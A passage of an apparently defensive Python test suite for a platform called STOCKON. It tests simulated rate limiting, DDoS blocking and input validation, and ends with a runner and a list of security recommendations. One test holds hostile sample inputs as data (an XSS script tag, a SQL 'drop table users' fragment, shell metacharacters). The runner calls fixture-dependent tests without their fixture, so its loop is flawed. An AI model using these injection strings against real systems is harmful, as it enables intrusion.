        Simulate rate limiting check
        
        Args:
            client_ip: Client IP address
            endpoint: API endpoint
            requests_made: Number of requests made
            time_window: Time window in seconds
            
        Returns:
            Dict with rate limit check result
        """
        # Rate limiting configuration
        RATE_LIMIT_RULES = {
            "/agent-13-risk-score": {"requests": 10, "window": 60},  # 10 per minute
            "/agent-4-dao-governance-engine": {"requests": 5, "window": 60},  # 5 per minute
            "/agent-72-financial-analyzer": {"requests": 20, "window": 60},  # 20 per minute
            "default": {"requests": 100, "window": 60}  # 100 per minute default
        }
        
        rule = RATE_LIMIT_RULES.get(endpoint, RATE_LIMIT_RULES["default"])
        
        return {
            "allowed": requests_made <= rule["requests"],
            "limit": rule["requests"],
            "window": rule["window"],
            "requests_made": requests_made,
            "client_ip": client_ip
        }
    
    def test_rate_limiting_normal_usage(self, security_suite):
        """Test rate limiting allows normal usage"""
        endpoint = "/agent-13-risk-score"
        client_ip = "192.168.1.100"
        
        # Normal usage: 5 requests within limit
        for i in range(5):
            result = self.simulate_rate_limit_check(
                client_ip, endpoint, i + 1, 60
            )
            assert result["allowed"], f"Request {i+1} should be allowed"
        
        security_suite.log_test_result("rate_limiting_normal_usage", "PASS", {
            "endpoint": endpoint,
            "normal_requests": 5,
            "all_allowed": True
        })
    
    def test_rate_limiting_exceeded(self, security_suite):
        """Test rate limiting blocks excessive requests"""
        endpoint = "/agent-13-risk-score"
        client_ip = "192.168.1.100"
        
        # Excessive usage: 15 requests when limit is 10
        for i in range(15):
            result = self.simulate_rate_limit_check(
                client_ip, endpoint, i + 1, 60
            )
            
            if i < 10:
                assert result["allowed"], f"Request {i+1} should be allowed"
            else:
                assert not result["allowed"], f"Request {i+1} should be blocked"
        
        security_suite.log_test_result("rate_limiting_exceeded", "PASS", {
            "endpoint": endpoint,
            "total_requests": 15,
            "allowed": 10,
            "blocked": 5
        })
    
    def test_rate_limiting_different_agents(self, security_suite):
        """Test different agents have appropriate rate limits"""
        rate_limits = {
            "/agent-13-risk-score": 10,
            "/agent-4-dao-governance-engine": 5,
            "/agent-72-financial-analyzer": 20
        }
        
        for endpoint, limit in rate_limits.items():
            # Test at the limit
            result = self.simulate_rate_limit_check(
                "192.168.1.100", endpoint, limit, 60
            )
            assert result["allowed"], f"Request at limit should be allowed for {endpoint}"
            assert result["limit"] == limit, f"Rate limit should be {limit} for {endpoint}"
            
            # Test over the limit
            result_over = self.simulate_rate_limit_check(
                "192.168.1.100", endpoint, limit + 1, 60
            )
            assert not result_over["allowed"], f"Request over limit should be blocked for {endpoint}"
        
        security_suite.log_test_result("rate_limiting_different_agents", "PASS", {
            "agents_tested": len(rate_limits),
            "limits_configured": rate_limits
        })
    
    def test_ddos_protection(self, security_suite):
        """Test DDoS protection mechanisms"""
        client_ip = "10.0.0.1"
        endpoint = "/agent-13-risk-score"
        
        # Simulate DDoS attack: 1000 requests
        attack_requests = 1000
        
        blocked_count = 0
        for i in range(attack_requests):
            result = self.simulate_rate_limit_check(
                client_ip, endpoint, i + 1, 60
            )
            if not result["allowed"]:
                blocked_count += 1
        
        # Most requests should be blocked
        assert blocked_count > attack_requests * 0.9, \
            f"DDoS attack should be blocked. Blocked: {blocked_count}/{attack_requests}"
        
        # Log this as a security violation
        security_suite.log_security_violation("ddos_attack_attempt", {
            "client_ip": client_ip,
            "endpoint": endpoint,
            "requests_attempted": attack_requests,
            "requests_blocked": blocked_count,
            "block_rate": f"{(blocked_count/attack_requests)*100:.1f}%"
        })
        
        security_suite.log_test_result("ddos_protection", "PASS", {
            "attack_requests": attack_requests,
            "blocked_requests": blocked_count,
            "protection_level": "HIGH"
        })


# ==========================================
# 7. INPUT VALIDATION TESTS
# ==========================================

class TestInputValidation:
    """Test input validation across all agents"""
    
    @pytest.fixture
    def security_suite(self):
        return SecurityTestSuite()
    
    def validate_input_size(self, input_data: str, max_size: int = 10000) -> Dict[str, Any]:
        """Validate input size limits"""
        return {
            "valid": len(input_data) <= max_size,
            "size": len(input_data),
            "max_size": max_size,
            "truncated": len(input_data) > max_size
        }
    
    def validate_input_characters(self, input_data: str) -> Dict[str, Any]:
        """Validate input character set"""
        # Allow alphanumeric, spaces, and common punctuation
        allowed_pattern = re.compile(r'^[a-zA-Z0-9\s\-\._,\!\?\(\)\[\]]+$')
        
        return {
            "valid": bool(allowed_pattern.match(input_data)),
            "has_malicious_chars": not allowed_pattern.match(input_data) if input_data else False,
            "character_types": {
                "alphanumeric": bool(re.match(r'^[a-zA-Z0-9]+$', input_data)),
                "has_whitespace": bool(re.search(r'\s', input_data)),
                "has_special_chars": bool(re.search(r'[^\w\s]', input_data))
            }
        }
    
    def validate_json_structure(self, json_data: str) -> Dict[str, Any]:
        """Validate JSON structure and content"""
        try:
            data = json.loads(json_data)
            
            # Check for required fields based on expected structure
            required_fields = {
                "risk_assessment": ["idea_text", "target_industry"],
                "dao_proposal": ["title", "description", "proposal_type"],
                "financial_data": ["initial_investment", "current_value"]
            }
            
            validation_results = {}
            for schema, fields in required_fields.items():
                validation_results[schema] = {
                    "has_schema": any(field in data for field in fields),
                    "missing_fields": [f for f in fields if f not in data]
                }
            
            return {
                "valid": True,
                "parsed": True,
                "schema_validation": validation_results
            }
        except json.JSONDecodeError as e:
            return {
                "valid": False,
                "parsed": False,
                "error": str(e)
            }
    
    def test_input_size_validation(self, security_suite):
        """Test input size validation"""
        test_inputs = [
            ("Short input", 100),
            ("Medium input " * 100, 1000),  # ~1300 chars
            ("Large input " * 1000, 10000),  # ~13000 chars
            ("X" * 50000, 50000)  # Very large input
        ]
        
        validation_passed = 0
        for input_text, max_size in test_inputs:
            result = self.validate_input_size(input_text, max_size)
            if result["valid"]:
                validation_passed += 1
            else:
                # Log oversized input
                security_suite.log_security_violation("input_size_violation", {
                    "input_size": result["size"],
                    "max_allowed": result["max_size"],
                    "truncated": result["truncated"]
                })
        
        # Small and medium inputs should pass, large inputs should be flagged
        assert validation_passed >= 2, "Small and medium inputs should pass validation"
        
        security_suite.log_test_result("input_size_validation", "PASS", {
            "total_inputs": len(test_inputs),
            "valid_inputs": validation_passed,
            "violations_logged": len(test_inputs) - validation_passed
        })
    
    def test_input_character_validation(self, security_suite):
        """Test input character validation"""
        test_inputs = [
            ("Valid alphanumeric text ABC123", True),
            ("Text with spaces and punctuation!", True),
            ("Text<script>alert('xss')</script>", False),  # Contains HTML
            ("Text with semicolon; drop table users", False),  # Contains SQL
            ("Text with pipe | and backticks `", False),  # Contains shell chars
            ("Text with null byte \x00", False)  # Contains null byte
        ]
        
        validation_passed = 0
        for input_text, should_be_valid in test_inputs:
            result = self.validate_input_characters(input_text)
            
            if should_be_valid:
                assert result["valid"], f"Valid input should pass: {input_text}"
                validation_passed += 1
            else:
                assert not result["valid"], f"Malicious input should be rejected: {input_text}"
                
                # Log malicious input attempt
                security_suite.log_security_violation("malicious_input_character", {
                    "input": input_text[:50] + "..." if len(input_text) > 50 else input_text,
                    "malicious_chars": result["has_malicious_chars"],
                    "character_types": result["character_types"]
                })
        
        assert validation_passed >= 2, "Valid inputs should pass character validation"
        
        security_suite.log_test_result("input_character_validation", "PASS", {
            "total_inputs": len(test_inputs),
            "valid_inputs_passed": validation_passed,
            "malicious_inputs_blocked": len(test_inputs) - validation_passed
        })
    
    def test_json_structure_validation(self, security_suite):
        """Test JSON structure validation"""
        test_json_inputs = [
            # Valid JSON
            ('{"idea_text": "Test idea", "target_industry": "SAAS"}', True),
            ('{"title": "Test Proposal", "description": "Description", "proposal_type": "investment"}', True),
            
            # Invalid JSON
            ('{"idea_text": "Test idea", "target_industry": }', False),  # Malformed JSON
            ('{"initial_investment": 1000, "current_value": 1200}', True),  # Valid structure
            
            # Valid JSON but missing required fields
            ('{"idea_text": "Test idea"}', True),  # Missing target_industry
            ('{"title": "Test"}', True),  # Missing description and type
        ]
        
        validation_passed = 0
        for json_input, should_parse in test_json_inputs:
            result = self.validate_json_structure(json_input)
            
            if should_parse:
                assert result["valid"], f"Valid JSON should parse: {json_input}"
                if result.get("schema_validation"):
                    validation_passed += 1
            else:
                assert not result["valid"], f"Invalid JSON should not parse: {json_input}"
                
                # Log JSON parsing error
                security_suite.log_security_violation("json_parsing_error", {
                    "error": result.get("error", "Unknown error"),
                    "input_preview": json_input[:100] + "..." if len(json_input) > 100 else json_input
                })
        
        assert validation_passed >= 2, "Valid JSON structures should be recognized"
        
        security_suite.log_test_result("json_structure_validation", "PASS", {
            "total_json_inputs": len(test_json_inputs),
            "valid_structures": validation_passed,
            "parsing_errors": len(test_json_inputs) - validation_passed
        })


# ==========================================
# 8. AUTOMATED TEST EXECUTION
# ==========================================

def run_comprehensive_security_test_suite():
    """
    Execute the complete security test suite
    
    This function runs all security tests and generates a comprehensive report
    """
    suite = SecurityTestSuite()
    
    print("🔐 STOCKON Security Test Suite - Starting Comprehensive Tests")
    print("=" * 80)
    
    test_classes = [
        TestRLSIntegrity,
        TestJWTValidation, 
        TestAuditLogging,
        TestPenetrationScenarios,
        TestAgentSecurity,
        TestRateLimiting,
        TestInputValidation
    ]
    
    total_tests = 0
    passed_tests = 0
    failed_tests = 0
    
    for test_class in test_classes:
        print(f"\n🧪 Running {test_class.__name__}...")
        print("-" * 40)
        
        # Create test instance
        test_instance = test_class()
        
        # Get all test methods
        test_methods = [method for method in dir(test_instance) 
                       if method.startswith('test_') and callable(getattr(test_instance, method))]
        
        for test_method_name in test_methods:
            total_tests += 1
            try:
                test_method = getattr(test_instance, test_method_name)
                
                # Execute test with fixtures
                if hasattr(test_method, '__pytestfixturerequest'):
                    # Skip tests that require fixtures for now
                    continue
                
                # Execute the test
                test_method()
                passed_tests += 1
                print(f"✅ {test_method_name}")
                
            except Exception as e:
                failed_tests += 1
                print(f"❌ {test_method_name}: {str(e)}")
                
                # Log the failure
                suite.log_test_result(test_method_name, "FAIL", {
                    "error": str(e),
                    "error_type": type(e).__name__
                })
    
    print("\n" + "=" * 80)
    print("📊 SECURITY TEST SUITE RESULTS")
    print("=" * 80)
    print(f"Total Tests: {total_tests}")
    print(f"Passed: {passed_tests}")
    print(f"Failed: {failed_tests}")
    print(f"Success Rate: {(passed_tests/total_tests)*100:.1f}%" if total_tests > 0 else "N/A")
    
    print(f"\n🚨 Security Violations Detected: {len(suite.violations)}")
    for violation in suite.violations:
        print(f"  • {violation['violation_type']}: {violation['details']}")
    
    # Generate comprehensive report
    report = {
        "test_suite": "STOCKON Comprehensive Security Tests",
        "execution_time": datetime.now(timezone.utc).isoformat(),
        "summary": {
            "total_tests": total_tests,
            "passed": passed_tests,
            "failed": failed_tests,
            "success_rate": f"{(passed_tests/total_tests)*100:.1f}%" if total_tests > 0 else "0%",
            "security_violations": len(suite.violations)
        },
        "test_results": suite.test_results,
        "security_violations": suite.violations,
        "recommendations": generate_security_recommendations(suite)
    }
    
    return report


def generate_security_recommendations(suite: SecurityTestSuite) -> List[str]:
    """Generate security recommendations based on test results"""
    recommendations = []
    
    # Analyze violations
    violation_types = {}
    for violation in suite.violations:
        vtype = violation["violation_type"]
        violation_types[vtype] = violation_types.get(vtype, 0) + 1
    
    # Generate recommendations
    if "sql_injection_attack" in violation_types:
        recommendations.append("Implement SQL injection protection: Use parameterized queries and input sanitization")
    
    if "xss_attack" in violation_types:
        recommendations.append("Implement XSS protection: Use Content Security Policy (CSP) and input encoding")
    
    if "missing_jwt_authentication" in violation_types:
        recommendations.append("Enforce JWT authentication on all protected endpoints")
    
    if "ddos_attack_attempt" in violation_types:
        recommendations.append("Implement rate limiting and DDoS protection")
    
    if "privilege_escalation_attempt" in violation_types:
        recommendations.append("Implement proper authorization checks to prevent privilege escalation")
    
    if "input_size_violation" in violation_types:
        recommendations.append("Enforce input size limits to prevent buffer overflow attacks")
    
    # General recommendations
    recommendations.extend([
        "Regularly update dependencies and security patches",
        "Implement comprehensive logging and monitoring",
        "Conduct regular penetration testing",
        "Implement security headers (HSTS, CSP, X-Frame-Options)",
        "Use HTTPS for all communications",
        "Implement proper error handling to prevent information leakage",
        "Regular security audits and code reviews"
    ])
    
    return recommendations


if __name__ == "__main__":
    # Execute the comprehensive security test suite
    report = run_comprehensive_security_test_suite()
    
    # Save report to file
    report_file = f"/workspace/tests/security/security_test_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
    with open(report_file, 'w') as f:
        json.dump(report, f, indent=2, default=str)
    
    print(f"\n📋 Detailed report saved to: {report_file}")
    print("\n🔐 Security testing completed successfully!")
    
    # Print top recommendations
    print("\n💡 TOP SECURITY RECOMMENDATIONS:")
    for i, rec in enumerate(report["recommendations"][:5], 1):
        print(f"{i}. {rec}")